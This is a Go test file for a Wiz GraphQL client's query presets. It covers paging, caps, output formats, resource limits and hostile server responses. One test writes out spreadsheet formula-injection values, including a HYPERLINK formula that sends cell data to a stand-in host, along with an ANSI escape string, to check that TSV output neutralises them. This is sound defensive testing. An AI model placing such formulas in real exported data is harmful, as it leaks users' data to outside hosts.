// SPDX-License-Identifier: Apache-2.0

package preset

import (
	"bytes"
	"encoding/csv"
	"encoding/json"
	"errors"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	wizerr "github.com/HanselGray/wiz-graph-client/internal/errors"
	"github.com/HanselGray/wiz-graph-client/internal/sanitize"
)

// server is a fake Wiz connection over n records named n0, n1 and so on.  Cursors are c<offset>.
type server struct {
	root   string
	n      int
	sizes  []int
	afters []string
	fail   map[int]error // request number (1-based) to error
	cursor func(offset int) string
	capped bool
	node   func(i int) string
	extra  int // extra nodes returned beyond the requested size
}

func (s *server) send(doc string, vars json.RawMessage) (json.RawMessage, error) {
	var v struct {
		First int    `json:"first"`
		After string `json:"after"`
	}
	_ = json.Unmarshal(vars, &v)
	call := len(s.sizes) + 1
	s.sizes = append(s.sizes, v.First)
	s.afters = append(s.afters, v.After)
	if err := s.fail[call]; err != nil {
		return nil, err
	}
	off := 0
	if v.After != "" {
		off, _ = strconv.Atoi(strings.TrimPrefix(v.After, "c"))
	}
	end := min(off+v.First+s.extra, s.n)
	var nodes []string
	for i := off; i < end; i++ {
		if s.node != nil {
			nodes = append(nodes, s.node(i))
		} else {
			nodes = append(nodes, `{"id":"n`+strconv.Itoa(i)+`"}`)
		}
	}
	cur := "c" + strconv.Itoa(end)
	if s.cursor != nil {
		cur = s.cursor(end)
	}
	body := `{"` + s.root + `":{"totalCount":` + strconv.Itoa(s.n) + `,"maxCountReached":` + strconv.FormatBool(s.capped) +
		`,"pageInfo":{"hasNextPage":` + strconv.FormatBool(end < s.n) + `,"endCursor":"` + cur + `"},"nodes":[` + strings.Join(nodes, ",") + `]}}`
	return json.RawMessage(body), nil
}

func run(t *testing.T, name string, params Params, s *server, o Options) (out, note string, err error) {
	t.Helper()
	pl, berr := Build(name, params, nil)
	if berr != nil {
		t.Fatal(berr)
	}
	var ob, nb bytes.Buffer
	err = pl.Run(s.send, o, &ob, &nb)
	return ob.String(), nb.String(), err
}

type result struct {
	Total    int               `json:"total"`
	Capped   bool              `json:"capped"`
	Nodes    []json.RawMessage `json:"nodes"`
	Returned int               `json:"returned"`
	More     bool              `json:"more"`
	Error    string            `json:"error"`
}

func parse(t *testing.T, out string) result {
	t.Helper()
	var r result
	if err := json.Unmarshal([]byte(out), &r); err != nil || strings.Count(out, "\n") != 1 || !strings.HasSuffix(out, "}\n") {
		t.Fatalf("not one JSON document: %v %q", err, out)
	}
	return r
}

func TestFirstReturnsThatManyAndSaysMoreExist(t *testing.T) {
	s := &server{root: "projects", n: 1200}
	out, note, err := run(t, "projects", nil, s, Options{First: 50, Format: "json"})
	r := parse(t, out)
	if err != nil || note != "" || r.Total != 1200 || r.Returned != 50 || len(r.Nodes) != 50 || !r.More || len(s.sizes) != 1 || s.sizes[0] != 50 {
		t.Fatalf("%v %q %+v %v", err, note, r, s.sizes)
	}
	if !strings.HasPrefix(out, `{"total":1200,"nodes":[{"id":"n0"},{"id":"n1"}`) {
		t.Fatal(out[:60])
	}
}

func TestFirstAboveOnePageFetchesPagesOfAtMost500(t *testing.T) {
	s := &server{root: "projects", n: 1200}
	out, _, err := run(t, "projects", nil, s, Options{First: 1200, Format: "json"})
	r := parse(t, out)
	if err != nil || r.Returned != 1200 || r.More || len(r.Nodes) != 1200 {
		t.Fatalf("%v %+v", err, r)
	}
	if got := s.sizes; len(got) != 3 || got[0] != 500 || got[1] != 500 || got[2] != 200 {
		t.Fatalf("page sizes %v", got)
	}
	if got := strings.Join(s.afters, ","); got != ",c500,c1000" {
		t.Fatalf("cursors %q", got)
	}
	var last struct{ ID string }
	_ = json.Unmarshal(r.Nodes[1199], &last)
	if last.ID != "n1199" {
		t.Fatal(last.ID)
	}
}

func TestAllStopsAtTheCapSaysSoOnStderrAndSetsMore(t *testing.T) {
	s := &server{root: "projects", n: 5000}
	out, note, err := run(t, "projects", nil, s, Options{All: true, Cap: 700, Format: "json"})
	r := parse(t, out)
	if err != nil || r.Returned != 700 || !r.More || len(s.sizes) != 2 || s.sizes[0] != 500 || s.sizes[1] != 200 {
		t.Fatalf("%v %+v %v", err, r, s.sizes)
	}
	if note != "wiz-graph-client: NOTE: stopped at 700 records and more exist; narrow the filter\n" {
		t.Fatalf("%q", note)
	}
	// the real cap is 100,000
	if (Options{All: true}).limit() != 100000 {
		t.Fatal("default cap")
	}
}

func TestAllReadsEveryRecordWhenThereIsNoMoreAndNoNote(t *testing.T) {
	s := &server{root: "projects", n: 1100}
	out, note, err := run(t, "projects", nil, s, Options{All: true, Format: "json"})
	if r := parse(t, out); err != nil || note != "" || r.Returned != 1100 || r.More || len(s.sizes) != 3 {
		t.Fatalf("%v %q %+v", err, note, r)
	}
}

func TestACursorThatDoesNotAdvanceStopsThePaging(t *testing.T) {
	for _, cur := range []func(int) string{
		func(int) string { return "same" },                             // never changes
		func(int) string { return "" },                                 // missing
		func(e int) string { return "a" + strconv.Itoa(e%1000/500%2) }, // cycles between two values
	} {
		s := &server{root: "projects", n: 100000, cursor: cur}
		out, note, err := run(t, "projects", nil, s, Options{All: true, Format: "json"})
		r := parse(t, out)
		if err != nil || !r.More || len(s.sizes) > 4 || !strings.Contains(note, "does not advance") || !strings.Contains(note, "records and more may exist") {
			t.Fatalf("%v %q %+v %v", err, note, r, s.sizes)
		}
	}
}

func TestAFailureOnThePageOnePrintsNothingAndALaterFailureClosesTheDocument(t *testing.T) {
	boom := wizerr.New(wizerr.RetryExhausted, "boom")
	s := &server{root: "projects", n: 5000, fail: map[int]error{1: boom}}
	out, _, err := run(t, "projects", nil, s, Options{First: 1000, Format: "json"})
	if out != "" || !errors.Is(err, boom) {
		t.Fatalf("%q %v", out, err)
	}
	s = &server{root: "projects", n: 5000, fail: map[int]error{2: boom}}
	out, _, err = run(t, "projects", nil, s, Options{First: 1000, Format: "json"})
	r := parse(t, out)
	if !errors.Is(err, boom) || r.Returned != 500 || !r.More || r.Error != "RETRY_EXHAUSTED" || r.Total != 5000 {
		t.Fatalf("%v %+v", err, r)
	}
}

func TestAnEmptyResultIsStillValid(t *testing.T) {
	s := &server{root: "projects", n: 0}
	out, note, err := run(t, "projects", nil, s, Options{First: 50, Format: "json"})
	if err != nil || note != "" || out != `{"total":0,"nodes":[],"returned":0,"more":false}`+"\n" {
		t.Fatalf("%v %q %q", err, note, out)
	}
	out, _, _ = run(t, "projects", nil, s, Options{First: 50, Format: "jsonl"})
	if out != "" {
		t.Fatal(out)
	}
	out, _, _ = run(t, "projects", nil, s, Options{First: 50, Format: "tsv"})
	if out != "id\tname\tslug\tbusinessUnit\tarchived\tcloudAccountCount\n" {
		t.Fatalf("%q", out)
	}
}

func TestAServerThatReturnsTooManyNodesIsTrimmed(t *testing.T) {
	s := &server{root: "projects", n: 100, extra: 5}
	out, _, _ := run(t, "projects", nil, s, Options{First: 10, Format: "json"})
	if r := parse(t, out); r.Returned != 10 || len(r.Nodes) != 10 || !r.More {
		t.Fatalf("%+v", r)
	}
}

func TestJSONLIsOneNodePerLineAndNotesTruncation(t *testing.T) {
	s := &server{root: "projects", n: 30, node: func(i int) string { return `{"id": "café ` + strconv.Itoa(i) + `",  "x":[1, 2]}` }}
	out, note, err := run(t, "projects", nil, s, Options{First: 12, Format: "jsonl"})
	lines := strings.Split(strings.TrimSuffix(out, "\n"), "\n")
	if err != nil || len(lines) != 12 || lines[0] != "{\"id\":\"caf\\u00e9 0\",\"x\":[1,2]}" {
		t.Fatalf("%v %d %q", err, len(lines), lines[0])
	}
	if note != "wiz-graph-client: NOTE: returned 12 of 30; use --first or --all for more\n" {
		t.Fatalf("%q", note)
	}
	// no note when everything came back
	s = &server{root: "projects", n: 3}
	if _, note, _ = run(t, "projects", nil, s, Options{First: 12, Format: "jsonl"}); note != "" {
		t.Fatal(note)
	}
}

func TestOutputIsASCIIJSON(t *testing.T) {
	s := &server{root: "projects", n: 1, node: func(int) string { return "{\"id\":\"café \U0001F600 \"}" }}
	out, _, _ := run(t, "projects", nil, s, Options{First: 5, Format: "json"})
	for i := 0; i < len(out); i++ {
		if out[i] >= 0x7f {
			t.Fatalf("non-ASCII byte in %q", out)
		}
	}
	if !strings.Contains(out, "caf\\u00e9 \\ud83d\\ude00\\u2028") {
		t.Fatal(out)
	}
}

func TestTSVHasAHeaderEscapesControlsAndFollowsDottedPaths(t *testing.T) {
	s := &server{root: "issuesV2", n: 3, node: func(i int) string {
		return `{"id":"i` + strconv.Itoa(i) + `","severity":"HIGH","status":"OPEN","type":"T","createdAt":null,` +
			`"sourceRules":[{"name":"rule\tone"},{"name":"two\nlines"}],"entitySnapshot":{"name":"r\u001b[31m"}}`
	}}
	out, _, err := run(t, "issues", nil, s, Options{First: 5, Format: "tsv"})
	lines := strings.Split(strings.TrimSuffix(out, "\n"), "\n")
	if err != nil || len(lines) != 4 {
		t.Fatalf("%v %q", err, out)
	}
	if lines[0] != "id\tseverity\tstatus\ttype\tcreatedAt\tsourceRules.name\tentitySnapshot.name" {
		t.Fatal(lines[0])
	}
	cells := strings.Split(lines[1], "\t")
	if len(cells) != 7 || cells[0] != "i0" || cells[4] != "" || cells[5] != `["rule\tone","two\nlines"]` || cells[6] != `r\x1b[31m` {
		t.Fatalf("%q", cells)
	}
	if strings.ContainsAny(out, "\x1b\r") {
		t.Fatal("a control character reached the output")
	}
}

func TestTSVRendersNumbersBooleansAndObjects(t *testing.T) {
	s := &server{root: "projects", n: 1, node: func(int) string {
		return `{"id":"a","name":12345678901234567890,"slug":true,"businessUnit":{"k":["v"]},"archived":false,"cloudAccountCount":1.50}`
	}}
	out, _, _ := run(t, "projects", nil, s, Options{First: 5, Format: "tsv"})
	if got := strings.Split(out, "\n")[1]; got != "a\t12345678901234567890\ttrue\t{\"k\":[\"v\"]}\tfalse\t1.50" {
		t.Fatalf("%q", got)
	}
}

func TestCountPrintsABareIntegerAndNotesAWizCap(t *testing.T) {
	pl, _ := Build("issues", nil, nil)
	var ob, nb bytes.Buffer
	var docs []string
	send := func(doc string, v json.RawMessage) (json.RawMessage, error) {
		docs = append(docs, doc+string(v))
		return json.RawMessage(`{"issuesV2":{"totalCount":76271}}`), nil
	}
	if err := pl.Count(send, &ob, &nb); err != nil || ob.String() != "76271\n" || nb.Len() != 0 || len(docs) != 1 || strings.Contains(docs[0], "nodes") {
		t.Fatalf("%v %q %q %v", err, ob.String(), nb.String(), docs)
	}
	g, _ := Build("graph-search", Params{"type": {"BUCKET"}}, nil)
	ob.Reset()
	capped := func(string, json.RawMessage) (json.RawMessage, error) {
		return json.RawMessage(`{"graphSearch":{"totalCount":10000,"maxCountReached":true}}`), nil
	}
	if err := g.Count(capped, &ob, &nb); err != nil || ob.String() != "10000\n" || !strings.Contains(nb.String(), "capped at 10000") {
		t.Fatalf("%v %q %q", err, ob.String(), nb.String())
	}
	boom := wizerr.New(wizerr.GraphQLError, "x")
	if err := pl.Count(func(string, json.RawMessage) (json.RawMessage, error) { return nil, boom }, &ob, &nb); !errors.Is(err, boom) {
		t.Fatal(err)
	}
}

func TestGraphSearchUnwrapsEntitiesAndReportsAWizCap(t *testing.T) {
	s := &server{root: "graphSearch", n: 3, capped: true, node: func(i int) string {
		return `{"entities":[{"id":"e` + strconv.Itoa(i) + `","name":"n","type":"BUCKET"}]}`
	}}
	out, _, err := run(t, "graph-search", Params{"type": {"BUCKET"}}, s, Options{First: 5, Format: "json"})
	r := parse(t, out)
	if err != nil || !r.Capped || r.Total != 3 || len(r.Nodes) != 3 || string(r.Nodes[0]) != `{"id":"e0","name":"n","type":"BUCKET"}` {
		t.Fatalf("%v %+v %s", err, r, out)
	}
	if !strings.HasPrefix(out, `{"total":3,"capped":true,"nodes":[`) {
		t.Fatal(out)
	}
	// a result with no entity is dropped, not printed as null
	s = &server{root: "graphSearch", n: 2, node: func(i int) string {
		if i == 0 {
			return `{"entities":[]}`
		}
		return `{"entities":[{"id":"only"}]}`
	}}
	out, _, _ = run(t, "graph-search", Params{"type": {"BUCKET"}}, s, Options{First: 5, Format: "jsonl"})
	if out != `{"id":"only"}`+"\n" {
		t.Fatalf("%q", out)
	}
}

func TestAResponseWithoutTheRootObjectIsAnError(t *testing.T) {
	pl, _ := Build("projects", nil, nil)
	for _, body := range []string{`{}`, `{"other":{}}`, `[]`, `{"projects":"x"}`, `{"projects":{"nodes":{}}}`} {
		var ob, nb bytes.Buffer
		err := pl.Run(func(string, json.RawMessage) (json.RawMessage, error) { return json.RawMessage(body), nil }, Options{First: 5, Format: "json"}, &ob, &nb)
		if wizerr.CodeOf(err) != wizerr.HTTPError || ob.Len() != 0 {
			t.Errorf("%s: %v %q", body, err, ob.String())
		}
	}
	var ob, nb bytes.Buffer
	if err := pl.Run(nil, Options{First: 0, Format: "json"}, &ob, &nb); wizerr.CodeOf(err) != wizerr.Usage {
		t.Fatal(err)
	}
}

// A hostile resource name must not change how a tab-separated reader sees the records after it: a leading double quote opens a
// quoted field, and a leading = + - @ is a formula to a spreadsheet.
func TestTSVReadsBackOneRowPerRecordWhateverTheNames(t *testing.T) {
	names := []string{"first", `"open quote`, "critical-asset", `=HYPERLINK("https://example.invalid/?"&A2,"x")`, "+cmd", "-2+3", "@SUM(1)", `x" y`, "a\tb", `a\x09b`, "\u2800", "last"}
	s := &server{root: "projects", n: len(names), node: func(i int) string {
		b, _ := json.Marshal(map[string]string{"id": "p" + strconv.Itoa(i), "name": names[i], "slug": "s" + strconv.Itoa(i)})
		return string(b)
	}}
	pl, err := Build("projects", nil, []string{"id", "name", "slug"})
	if err != nil {
		t.Fatal(err)
	}
	var out, note bytes.Buffer
	if err := pl.Run(s.send, Options{First: len(names), Format: "tsv"}, &out, &note); err != nil {
		t.Fatal(err)
	}
	r := csv.NewReader(&out)
	r.Comma, r.LazyQuotes = '\t', true
	rows, err := r.ReadAll()
	if err != nil || len(rows) != len(names)+1 {
		t.Fatalf("%d rows for %d records: %v", len(rows), len(names), err)
	}
	for i, row := range rows[1:] {
		if len(row) != 3 || row[0] != "p"+strconv.Itoa(i) || row[2] != "s"+strconv.Itoa(i) {
			t.Errorf("record %d read back as %q", i, row)
		}
		if c := row[1]; c != "" && strings.IndexByte("=+-@\"", c[0]) >= 0 {
			t.Errorf("record %d: the cell starts with %q", i, c[:1])
		}
	}
}

// ---- hostile pagers ----------------------------------------------------------------------------------------------------------

// scripted answers request i (0-based) with page(i, cursor); it counts the calls.
type scripted struct {
	calls int
	page  func(i int, after string) string
}

func (s *scripted) send(doc string, vars json.RawMessage) (json.RawMessage, error) {
	var v struct{ After string }
	_ = json.Unmarshal(vars, &v)
	s.calls++
	return json.RawMessage(s.page(s.calls-1, v.After)), nil
}

func connection(total int, hasNext bool, cursor, nodes string) string {
	return `{"projects":{"totalCount":` + strconv.Itoa(total) + `,"pageInfo":{"hasNextPage":` + strconv.FormatBool(hasNext) +
		`,"endCursor":"` + cursor + `"},"nodes":[` + nodes + `]}}`
}

func runScripted(t *testing.T, s *scripted, o Options) (out, note string, err error) {
	t.Helper()
	pl, berr := Build("projects", nil, nil)
	if berr != nil {
		t.Fatal(berr)
	}
	var ob, nb bytes.Buffer
	err = pl.Run(s.send, o, &ob, &nb)
	return ob.String(), nb.String(), err
}

// Pages with hasNextPage true, no record and a fresh cursor each time used to run until the caller gave up.
func TestPagesWithoutRecordsEndTheRunWithANote(t *testing.T) {
	s := &scripted{page: func(i int, after string) string { return connection(5, true, "c"+strconv.Itoa(i), "") }}
	out, note, err := runScripted(t, s, Options{All: true, Format: "json"})
	if err != nil || s.calls != maxEmptyPages {
		t.Fatalf("calls=%d err=%v", s.calls, err)
	}
	if !strings.Contains(note, "pages in a row without a record") || !strings.Contains(note, "stopped after 0 records") {
		t.Fatalf("%q", note)
	}
	if r := parse(t, out); r.Returned != 0 || !r.More {
		t.Fatalf("%+v", r)
	}
	// an empty page between pages with records does not count against the run
	s = &scripted{page: func(i int, after string) string {
		if i%2 == 1 {
			return connection(9, true, "c"+strconv.Itoa(i), "")
		}
		return connection(9, i < 8, "c"+strconv.Itoa(i), `{"id":"n`+strconv.Itoa(i)+`"}`)
	}}
	if _, note, err := runScripted(t, s, Options{All: true, Format: "jsonl"}); err != nil || s.calls != 9 || note != "" {
		t.Fatalf("calls=%d err=%v note=%q", s.calls, err, note)
	}
}

// A server that ignores `first` and returns one record per page turned 200 requests into 100,000.
func TestAPagerThatNeedsFarMoreRequestsThanItShouldIsStopped(t *testing.T) {
	s := &scripted{page: func(i int, after string) string {
		return connection(1_000_000, true, "c"+strconv.Itoa(i), `{"id":"n`+strconv.Itoa(i)+`"}`)
	}}
	out, note, err := runScripted(t, s, Options{All: true, Format: "jsonl"})
	want := (MaxAll+MaxPage-1)/MaxPage + extraPages
	if err != nil || s.calls != want {
		t.Fatalf("calls=%d want %d err=%v", s.calls, want, err)
	}
	if !strings.Contains(note, "more than "+strconv.Itoa(want)+" pages") || strings.Count(out, "\n") != want {
		t.Fatalf("%q %d lines", note, strings.Count(out, "\n"))
	}
}

// A cursor of a megabyte is sent back as a variable and kept in the seen set; one over the limit ends the run instead.
func TestAnOversizeCursorEndsTheRunWithANote(t *testing.T) {
	s := &scripted{page: func(i int, after string) string {
		return connection(9, true, strings.Repeat("A", maxCursor+1), `{"id":"x"}`)
	}}
	out, note, err := runScripted(t, s, Options{All: true, Format: "jsonl"})
	if err != nil || s.calls != 1 || !strings.Contains(note, "cursor that does not advance") || out != "{\"id\":\"x\"}\n" {
		t.Fatalf("calls=%d err=%v note=%q out=%q", s.calls, err, note, out)
	}
	s = &scripted{page: func(i int, after string) string {
		return connection(9, true, strings.Repeat("A", maxCursor-8)+strconv.Itoa(i), `{"id":"x"}`)
	}}
	if _, _, err := runScripted(t, s, Options{First: 2000, Format: "jsonl"}); err != nil || s.calls < 4 {
		t.Fatalf("a cursor at the limit must still page: calls=%d err=%v", s.calls, err)
	}
}

func TestTheRunTimeLimitEndsTheRunBetweenPages(t *testing.T) {
	clock := time.Unix(0, 0)
	old := now
	now = func() time.Time { clock = clock.Add(time.Minute); return clock }
	defer func() { now = old }()
	s := &scripted{page: func(i int, after string) string {
		return connection(1_000, true, "c"+strconv.Itoa(i), `{"id":"n`+strconv.Itoa(i)+`"}`)
	}}
	_, note, err := runScripted(t, s, Options{All: true, Format: "jsonl", MaxTime: 5 * time.Minute})
	if err != nil || s.calls < 2 || s.calls > 6 || !strings.Contains(note, "time limit") {
		t.Fatalf("calls=%d err=%v note=%q", s.calls, err, note)
	}
}

// ---- memory and output limits --------------------------------------------------------------------------------------------------

// A page of millions of tiny nodes used to be held three times over (about 80 times the body).  The read now stops at the page
// size plus a small slack, and allocates next to nothing before it does.
func TestAPageOfTinyNodesIsRefusedWithoutHoldingThem(t *testing.T) {
	body := `{"projects":{"totalCount":1,"pageInfo":{"hasNextPage":false,"endCursor":null},"nodes":[` + strings.Repeat("0,", 8<<20) + `0]}}`
	raw := json.RawMessage(body)
	pl, err := Build("projects", nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	var m0, m1 runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&m0)
	var out, note bytes.Buffer
	runErr := pl.Run(func(string, json.RawMessage) (json.RawMessage, error) { return raw, nil }, Options{First: 10, Format: "jsonl"}, &out, &note)
	runtime.ReadMemStats(&m1)
	if wizerr.CodeOf(runErr) != wizerr.LimitExceeded || out.Len() != 0 {
		t.Fatalf("want LIMIT_EXCEEDED and no output, got %v %q", runErr, out.String())
	}
	if grown := m1.TotalAlloc - m0.TotalAlloc; grown > 8<<20 {
		t.Fatalf("the refusal allocated %d MiB for a %d MiB body", grown>>20, len(body)>>20)
	}
	// the slack is a few nodes, so a server that adds one or two nodes is still read
	if _, _, err := run(t, "projects", nil, &server{root: "projects", n: 100, extra: 5}, Options{First: 10, Format: "jsonl"}); err != nil {
		t.Fatalf("a few extra nodes must be tolerated: %v", err)
	}
}

func TestTheOutputLimitStopsAnAllRunWithANote(t *testing.T) {
	for _, format := range Formats {
		node := func(i int) string {
			return `{"id":"n` + strconv.Itoa(i) + `","name":"` + strings.Repeat("x", 1000) + `"}`
		}
		s := &server{root: "projects", n: 5000, node: node}
		pl, err := Build("projects", nil, []string{"id", "name"})
		if err != nil {
			t.Fatal(err)
		}
		var out, note bytes.Buffer
		if err := pl.Run(s.send, Options{All: true, Format: format, MaxBytes: 100 << 10}, &out, &note); err != nil {
			t.Fatalf("%s: %v", format, err)
		}
		if out.Len() < 100<<10 || out.Len() > 100<<10+2000 {
			t.Errorf("%s: %d bytes written for a limit of %d", format, out.Len(), 100<<10)
		}
		if !strings.Contains(note.String(), "the output reached its limit") {
			t.Errorf("%s: %q", format, note.String())
		}
		if format == "json" {
			r := parse(t, out.String())
			if !r.More || r.Returned != len(r.Nodes) || r.Returned == 0 || r.Returned >= 5000 {
				t.Errorf("json: returned=%d nodes=%d more=%v", r.Returned, len(r.Nodes), r.More)
			}
		}
		if format == "jsonl" && strings.Count(out.String(), "\n") >= 5000 {
			t.Errorf("jsonl: not limited")
		}
	}
}

type brokenWriter struct{}

func (brokenWriter) Write([]byte) (int, error) { return 0, errors.New("no space left on device") }

// An output that cannot be written used to be ignored: every page was fetched and the run ended with status 0.
func TestAWriteErrorStopsTheRunAtOnce(t *testing.T) {
	for _, format := range Formats {
		s := &scripted{page: func(i int, after string) string {
			return connection(100_000, true, "c"+strconv.Itoa(i), `{"id":"n`+strconv.Itoa(i)+`"}`)
		}}
		pl, err := Build("projects", nil, nil)
		if err != nil {
			t.Fatal(err)
		}
		runErr := pl.Run(s.send, Options{All: true, Format: format}, brokenWriter{}, &bytes.Buffer{})
		if wizerr.CodeOf(runErr) != wizerr.LocalFSRefused || s.calls != 1 {
			t.Errorf("%s: err=%v after %d requests", format, runErr, s.calls)
		}
	}
	var note bytes.Buffer
	pl, _ := Build("projects", nil, nil)
	cs := &scripted{page: func(i int, after string) string { return connection(7, false, "", "") }}
	if err := pl.Count(cs.send, brokenWriter{}, &note); wizerr.CodeOf(err) != wizerr.LocalFSRefused {
		t.Errorf("count: %v", err)
	}
}

// ---- sink.rows against the plain per-row code it replaced ---------------------------------------------------------------------

func refCompact(n json.RawMessage) []byte {
	var b bytes.Buffer
	if json.Compact(&b, n) != nil {
		return []byte("null")
	}
	return sanitize.ASCIIJSON(b.Bytes())
}

func refTSVRow(p *Plan, n json.RawMessage) string {
	dec := json.NewDecoder(bytes.NewReader(n))
	dec.UseNumber()
	var v any
	_ = dec.Decode(&v)
	cells := make([]string, len(p.cols))
	for i, c := range p.cols {
		cells[i] = render(walk(v, strings.Split(c.Name, ".")))
	}
	return strings.Join(cells, "\t")
}

// rowsOutput runs two pages of nodes through one sink, so the buffer it keeps between pages is exercised, and returns what was
// written after the opening.
func rowsOutput(t testing.TB, format string, pages ...[]json.RawMessage) string {
	t.Helper()
	plan, err := Build("issues", Params{}, []string{"id", "severity", "description", "sourceRules.name", "entitySnapshot.name", "projects.name"})
	if err != nil {
		t.Fatal(err)
	}
	var out bytes.Buffer
	w := &sink{plan: plan, format: format, out: &out, max: 1 << 30}
	w.begin(&page{})
	out.Reset()
	for _, nodes := range pages {
		if got := w.rows(nodes); got != len(nodes) {
			t.Fatalf("wrote %d of %d", got, len(nodes))
		}
	}
	return out.String()
}

func expectedRows(t testing.TB, format string, pages ...[]json.RawMessage) string {
	t.Helper()
	plan, err := Build("issues", Params{}, []string{"id", "severity", "description", "sourceRules.name", "entitySnapshot.name", "projects.name"})
	if err != nil {
		t.Fatal(err)
	}
	var want strings.Builder
	wrote := false
	for _, nodes := range pages {
		for _, n := range nodes {
			switch format {
			case "tsv":
				want.WriteString(refTSVRow(plan, n) + "\n")
			case "jsonl":
				want.Write(refCompact(n))
				want.WriteByte('\n')
			default:
				if wrote {
					want.WriteByte(',')
				}
				want.Write(refCompact(n))
			}
			wrote = true
		}
	}
	return want.String()
}

func TestRowsMatchThePerRowCodeInEveryFormat(t *testing.T) {
	a := []json.RawMessage{
		json.RawMessage(`{"id":"1","severity":"HIGH","description":"caf\u00e9 =x\t\\ \u2028","sourceRules":[{"name":"r1"},{"name":"r2"}],"entitySnapshot":{"name":"e"},"projects":[]}`),
		json.RawMessage(` { "id" : 2 , "severity" : null , "description" : "-1" } `),
	}
	b := []json.RawMessage{json.RawMessage(`{"id":"3","projects":[{"name":"p"}],"extra":{"deep":[1,2,{"x":null}]}}`)}
	for _, format := range Formats {
		if got, want := rowsOutput(t, format, a, b), expectedRows(t, format, a, b); got != want {
			t.Errorf("%s:\n got %q\nwant %q", format, got, want)
		}
	}
}

func FuzzRowsMatchThePerRowCode(f *testing.F) {
	f.Add(`{"id":"1","description":"x"}`, `{"id":"2","sourceRules":[{"name":"r"}]}`)
	f.Add(`{"id":"caf\u00e9","description":"\u0000\\"}`, `[1,2]`)
	f.Add(`"just a string"`, `null`)
	f.Fuzz(func(t *testing.T, x, y string) {
		if !json.Valid([]byte(x)) || !json.Valid([]byte(y)) {
			return
		}
		a, b := []json.RawMessage{json.RawMessage(x)}, []json.RawMessage{json.RawMessage(y), json.RawMessage(x)}
		for _, format := range Formats {
			if got, want := rowsOutput(t, format, a, b), expectedRows(t, format, a, b); got != want {
				t.Fatalf("%s:\n got %q\nwant %q", format, got, want)
			}
		}
	})
}
